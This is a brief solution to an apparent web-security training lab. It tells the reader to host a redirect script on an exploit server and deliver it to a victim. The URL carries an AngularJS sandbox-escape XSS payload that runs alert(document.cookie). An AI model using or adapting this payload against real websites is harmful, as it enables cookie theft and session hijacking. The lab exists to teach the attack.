1. Go to the exploit server and paste the following code, replacing `YOUR-LAB-ID` with your lab ID:
    
    `<script> location='https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27%3E#x'; </script>`
2. Click "Store" and "Deliver exploit to victim".